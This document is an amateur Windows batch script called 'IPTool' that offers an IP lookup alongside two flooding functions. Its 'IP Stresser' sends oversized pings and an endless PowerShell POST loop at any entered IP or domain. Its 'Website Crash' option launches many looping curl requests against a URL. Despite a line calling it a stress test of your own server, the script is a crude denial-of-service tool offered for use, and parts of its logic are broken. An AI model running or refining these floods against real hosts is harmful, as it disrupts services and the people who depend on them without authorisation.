@chcp 65001 >nul

@echo off
title IPTool - IP Stresser & Lookup
color 0C
mode con: cols=100 lines=60

:menu
cls
echo.
echo   ██▓ ▄████▄   ▒█████   ███▄    █ ██▒   █▓
echo  ▓██▒▒██▀ ▀█  ▒██▒  ██▒ ██ ▀█   █▓██░   █▒
echo  ▒██▒▒▓█    ▄ ▒██░  ██▒▓██  ▀█ ██▒▓██  █▒░
echo  ░██░▒▓▓▄ ▄██▒▒██   ██░▓██▒  ▐▌██▒ ▒██ █░░
echo  ░██░▒ ▓███▀ ░░ ████▓▒░▒██░   ▓██░  ▒▀█░  
echo  ░▓  ░ ░▒ ▒  ░░ ▒░▒░▒░ ░ ▒░   ▒ ▒   ░ ▐░  
echo   ▒ ░  ░  ▒     ░ ▒ ▒░ ░ ░░   ░ ▒░  ░ ░░  
echo   ▒ ░░        ░ ░ ░ ▒     ░   ░ ░     ░░  
echo   ░  ░ ░          ░ ░           ░      ░  
echo     ░                                ░   
echo       
echo      
echo     
echo                 made by iconic
echo          https://discord.gg/pujGvjeX3q
echo .      
echo   
echo.
echo 1. IP Stresser (Ping + HTTP Flood)
echo 2. IP Lookup (Geo, ISP, Hostname, etc.)
echo 3. Website Crash  (HTTP Flood)
echo 4. Exit
echo.
set /p choice=[1;36mPick an option (1-4): [0m

if "%choice%"=="1" goto stresser
if "%choice%"=="2" goto iplookup
if "%choice%"=="3" goto crashsite
if "%choice%"=="4" goto exit
echo Invalid choice! Press any key...
pause >nul
goto menu

:stresser
cls
echo.
echo [1;31m╔════════════════════════════════════════════════════╗[0m
echo [1;31m║               I P   S T R E S S E R                    ║[0m
echo [1;31m╚════════════════════════════════════════════════════╝[0m
echo.
echo [1;33i donnt know what to put here ![0m
set /p target=[1;36mEnter target IP or domain: [0m
set /p threads=[1;36mThreads (1-100, default 50): [0m
if "%threads%"=="" set threads=50
set /p duration=[1;36mSeconds (default 30): [0m
if "%duration%"=="" set duration=30

echo [1;32mStarting flood on %target%...[0m
start /b cmd /c "for /l %%i in (1,1,%threads%) do (ping -n 1 -l 65500 %target% >nul 2>&1)"
start /b cmd /c "powershell -Command \"while ($true) { Invoke-WebRequest -Uri 'http://%target%' -Method Post -Body 'stress' -UseBasicParsing >nul }\""
timeout /t %duration% >nul
taskkill /f /im ping.exe >nul 2>&1
taskkill /f /im powershell.exe >nul 2>&1
echo [1;32mStress complete![0m
pause
goto menu

:iplookup
cls
echo.
echo [1;31m╔════════════════════════════════════════════════════╗[0m
echo [1;31m║               I P   L O O K U P                        ║[0m
echo [1;31m╚════════════════════════════════════════════════════╝[0m
echo.
set /p ip=[1;36mEnter IP or Domain: [0m
echo [1;33mFetching info...[0m
curl -s "http://ip-api.com/json/%ip%" | findstr /i "status message country city regionName isp org as lat lon timezone proxy hosting"
echo.
pause
goto menu

:crashsite
cls
echo.
echo [1;31m╔════════════════════════════════════════════════════════════╗[0m
echo [1;31m║        W E B S I T E   C R A S H   S I M U L A T O R           ║[0m
echo [1;31m╚════════════════════════════════════════════════════════════╝[0m
echo.
echo [1;33mlabubu tuff ![0m
echo [1;33mThis sends massive HTTP requests to stress-test your server.[0m
echo.
set /p url=[1;36mEnter your website URL (e.g. http://your-site.com): [0m
set /p threads=[1;36mThreads/Requests per second (10-200, default 50): [0m
if "%threads%"=="" set threads=50
set /p duration=[1;36mDuration in seconds (default 30): [0m
if "%duration%"=="" set duration=30
set /p method=[1;36mMethod (GET or POST, default GET): [0m
if "%method%"=="" set method=GET

echo.
echo [1;32mStarting HTTP flood on %url% ...[0m
echo [1;33mThreads: %threads%   Duration: %duration%s   Method: %method%[0m
echo.

:: Simple progress bar
set /a count=0
:progress
set /a count+=1
set /a percent=count*100/%duration%
set /a bar=percent/2
echo|set /p=[1;32m[[0m
for /l %%i in (1,1,%bar%) do echo|set /p=[1;32m#[0m
for /l %%i in (%bar%,1,49) do echo|set /p=[1;37m-[0m
echo|set /p=[1;32m] %percent%%[0m
echo [1;33m  Flooding...[0m
timeout /t 1 /nobreak >nul
if %count% lss %duration% goto progress

:: Actual HTTP flood (curl in loop)
for /l %%i in (1,1,%threads%) do (
    start /b cmd /c "for /l %%j in (1,1,999999) do curl -s -%method% %url% >nul 2>&1"
)

timeout /t %duration% /nobreak >nul

taskkill /f /im curl.exe >nul 2>&1

echo.
echo [1;32mHTTP flood complete![0m
echo [1;33mTarget: %url%[0m
echo [1;33mThreads: %threads%   Duration: %duration%s[0m
echo.
pause
goto menu

:exit
cls
echo [1;32mggs [0m
timeout /t 2 >nul
exit